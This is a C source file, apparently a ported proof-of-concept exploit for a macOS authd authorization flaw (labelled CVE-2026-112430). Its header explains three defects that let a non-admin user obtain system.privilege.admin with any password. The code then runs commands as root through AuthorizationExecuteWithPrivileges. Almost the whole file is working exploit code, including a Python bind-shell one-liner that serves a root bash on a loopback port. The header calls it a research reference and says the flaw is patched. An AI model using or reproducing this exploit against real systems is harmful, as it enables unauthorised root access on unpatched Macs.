/*
 * poc_authd_ruleskip.c — authd credential-evaluation bypass: local privilege
 * escalation to root without any password.
 *
 * Ported from hrtowii/authd_nday (https://github.com/hrtowii/authd_nday),
 * public analysis and PoC for CVE-2026-112430 (macOS local root, reported to
 * Apple by ruitong). Upstream has no license file; kept here as a research
 * reference for W0lfSword and not part of the shipped iOS engine.
 *
 * macOS only — PATCHED IN macOS 27.2. Verified upstream on macOS 26.5.1
 * (25F80, Security.framework 61901.120.67) from a throwaway non-admin account
 * over SSH, ad-hoc signed, no entitlements.
 *
 * Three defects in /usr/libexec/authd compose:
 *
 *   1. The "config.add." meta-right is class ALLOW, so any code-signed process
 *      (an ad-hoc signature suffices) may add a new right without
 *      authentication. We add R1 = {class:user, group:admin, shared:true,
 *      mechanisms:["builtin:authenticate"]} — the only rule shape whose sole
 *      mechanism is authd's own password check, with no privileged fallback.
 *
 *   2. authd marks credentials as "provided" on the client's word alone:
 *      _parse_environment sets credentialsProvided = true as soon as a
 *      username and a password string are present in the environment
 *      (engine.m:1338) — before checkpw_internal runs (engine.m:1347) — and
 *      the checkpw failure path does not revoke it. The password is
 *      decoration; any string works.
 *
 *   3. _evaluate_mechanisms skips the plain "builtin:authenticate" mechanism
 *      when credentialsProvided is set (engine.m:610) and the loop result
 *      was initialised to ALLOW (engine.m:530); _evaluate_authentication then
 *      fabricates a valid credential for the client-named user (engine.m:832,
 *      credential_create — valid for any existing account, credential.c:119).
 *
 * So one AuthorizationCopyRights call requesting [R1, system.privilege.admin]
 * grants the admin right to a credential we invented, without any password
 * being verified. The grant is then consumed with
 * AuthorizationExecuteWithPrivileges (the setuid security_authtrampoline),
 * which re-authorizes it and runs the requested tool as root.
 *
 * Usage:
 *   ./poc_authd_ruleskip <admin-username>              interactive root shell
 *   ./poc_authd_ruleskip <admin-username> "id -u"      run one command as root
 *
 * The trampoline grants euid=0 with ruid=<caller>, and bash/zsh reset euid to
 * uid unless invoked with -p, so every shell hop here uses -p. It also does
 * not forward the caller's stdin, which is why the interactive mode uses a
 * loopback listener (connect with: nc 127.0.0.1 4242).
 *
 * One grant per login session: authd stores the credential clone in the
 * per-session store and later evaluations in the same session see it expired
 * and deny. Re-run from a fresh login session.
 *
 * Build: clang -framework Security -framework CoreFoundation \
 *            poc_authd_ruleskip.c -o poc_authd_ruleskip
 */

#include <CoreFoundation/CoreFoundation.h>
#include <Security/Authorization.h>
#include <Security/AuthorizationTags.h>
#include <Security/AuthorizationDB.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <signal.h>
#include <errno.h>

#define RIGHT_NAME  "com.evil.poc.r1"
#define ADMIN_RIGHT "system.privilege.admin"

/* the password is deliberately wrong: the bypass never verifies it */
#define WRONG_PASS  "definitely-wrong-password"

static const char *osstatus_str(OSStatus st)
{
    switch (st) {
    case errAuthorizationSuccess:            return "errAuthorizationSuccess";
    case errAuthorizationDenied:             return "errAuthorizationDenied";
    case errAuthorizationCanceled:           return "errAuthorizationCanceled";
    case errAuthorizationInteractionNotAllowed: return "errAuthorizationInteractionNotAllowed";
    case errAuthorizationToolExecuteFailure: return "errAuthorizationToolExecuteFailure";
    default:                                 return "other";
    }
}

/* the enabler: config.add.<name> is class ALLOW */
static OSStatus add_right(AuthorizationRef authRef)
{
    CFTypeRef mechs[] = { CFSTR("builtin:authenticate") };
    CFArrayRef mechArr = CFArrayCreate(kCFAllocatorDefault, mechs, 1,
                                       &kCFTypeArrayCallBacks);
    CFStringRef keys[] = { CFSTR("class"), CFSTR("group"), CFSTR("shared"),
                           CFSTR("mechanisms") };
    CFTypeRef vals[] = { CFSTR("user"), CFSTR("admin"), kCFBooleanTrue, mechArr };
    CFDictionaryRef ruleset = CFDictionaryCreate(kCFAllocatorDefault,
        (const void **)keys, (const void **)vals, 4,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);

    OSStatus st = AuthorizationRightSet(authRef, RIGHT_NAME, ruleset,
                                        CFSTR("poc"), NULL, NULL);
    CFRelease(mechArr);
    CFRelease(ruleset);
    return st;
}

/* one CopyRights call: [R1, system.privilege.admin] with a wrong password */
static OSStatus grant_admin(AuthorizationRef authRef, const char *adminUser)
{
    AuthorizationItem rights[2] = {
        { RIGHT_NAME,  0, NULL, 0 },
        { ADMIN_RIGHT, 0, NULL, 0 },
    };
    AuthorizationItemSet rightSet = { 2, rights };
    AuthorizationItem envItems[3] = {
        { kAuthorizationEnvironmentUsername, strlen(adminUser), (void *)adminUser, 0 },
        { kAuthorizationEnvironmentPassword, strlen(WRONG_PASS), (void *)WRONG_PASS, 0 },
        { kAuthorizationEnvironmentShared,   1, "1", 0 },
    };
    AuthorizationItemSet envSet = { 3, envItems };
    AuthorizationItemSet *granted = NULL;

    printf("[*] requesting [%s, %s] as user '%s' (password: %s)\n",
           RIGHT_NAME, ADMIN_RIGHT, adminUser, WRONG_PASS);

    OSStatus st = AuthorizationCopyRights(authRef, &rightSet, &envSet,
        kAuthorizationFlagExtendRights | kAuthorizationFlagSkipInternalAuth |
        kAuthorizationFlagPreAuthorize, &granted);
    printf("[*] CopyRights -> %d (%s)\n", (int)st, osstatus_str(st));

    if (st == errAuthorizationSuccess && granted) {
        for (UInt32 i = 0; i < granted->count; i++)
            printf("    granted: %s\n", granted->items[i].name);
    }
    if (granted) free(granted);
    return st;
}

/* run /bin/zsh as root through the setuid authorization trampoline.
 * cmd == NULL -> interactive root shell via a loopback listener (the
 * trampoline does not forward our stdin); cmd != NULL -> one command. */
static void run_as_root(AuthorizationRef authRef, const char *cmd)
{
    FILE *comm = NULL;
    char *args1[] = { NULL };
    char *argsC[] = { "-p", "-c", (char *)cmd, NULL };
    char **args = (cmd && *cmd) ? argsC : args1;

    printf("[*] AuthorizationExecuteWithPrivileges(/bin/zsh %s)\n",
           (cmd && *cmd) ? "-p -c <command>" : "(listener)");
    OSStatus st = AuthorizationExecuteWithPrivileges(authRef, "/bin/zsh", 0, args, &comm);
    printf("[*] execute -> %d (%s)\n", (int)st, osstatus_str(st));
    if (st != errAuthorizationSuccess) { if (comm) fclose(comm); return; }

    alarm(0); /* interactive/root work may take longer than the safety alarm */

    char buf[4096];
    for (;;) {
        ssize_t n = read(fileno(comm), buf, sizeof buf);
        if (n <= 0) break;
        fwrite(buf, 1, (size_t)n, stdout);
        fflush(stdout);
    }
    if (comm) fclose(comm);
}

int main(int argc, char **argv)
{
    if (argc < 2) {
        fprintf(stderr, "usage: %s <admin-username> [\"command to run as root\"]\n", argv[0]);
        return 10;
    }
    const char *adminUser = argv[1];
    const char *cmd = (argc > 2) ? argv[2] : NULL;

    signal(SIGALRM, SIG_DFL);
    alarm(120);

    printf("[*] uid=%d euid=%d\n", getuid(), geteuid());

    AuthorizationRef authRef = NULL;
    OSStatus st = AuthorizationCreate(NULL, NULL, kAuthorizationFlagDefaults, &authRef);
    if (st != errAuthorizationSuccess) {
        printf("[!] AuthorizationCreate failed: %d (%s)\n", (int)st, osstatus_str(st));
        return 1;
    }

    /* 1. add the right whose only mechanism authd will skip */
    st = add_right(authRef);
    if (st != errAuthorizationSuccess) {
        /* an earlier interrupted run may have left it; reuse it */
        CFDictionaryRef def = NULL;
        if (AuthorizationRightGet(RIGHT_NAME, &def) == errAuthorizationSuccess && def) {
            CFRelease(def);
            printf("[*] right already exists (%d) — reusing\n", (int)st);
        } else {
            printf("[!] right-add failed: %d (%s)\n", (int)st, osstatus_str(st));
            return 1;
        }
    } else {
        printf("[+] added right %s {class:user, group:admin, shared:true, "
               "mechanisms:[builtin:authenticate]}\n", RIGHT_NAME);
    }

    /* 2. grant system.privilege.admin without a password */
    st = grant_admin(authRef, adminUser);
    if (st != errAuthorizationSuccess) {
        printf("[!] denied — nothing to do (already granted in this session? "
               "use a fresh login)\n");
        AuthorizationFree(authRef, kAuthorizationFlagDefaults);
        return 1;
    }

    /* 3. consume the grant as root */
    if (cmd && *cmd) {
        run_as_root(authRef, cmd);
    } else {
        printf("[+] starting root listener on 127.0.0.1:4242\n");
        printf("[+] connect from another terminal:  nc 127.0.0.1 4242\n");
        run_as_root(authRef,
            "/usr/bin/python3 -c 'import socket,pty,os;"
            "s=socket.socket();s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1);"
            "s.bind((\"127.0.0.1\",4242));s.listen(1);"
            "c,a=s.accept();"
            "os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);"
            "pty.spawn([\"/bin/bash\",\"-p\"])'");
    }

    AuthorizationFree(authRef, kAuthorizationFlagDefaults);
    return 0;
}
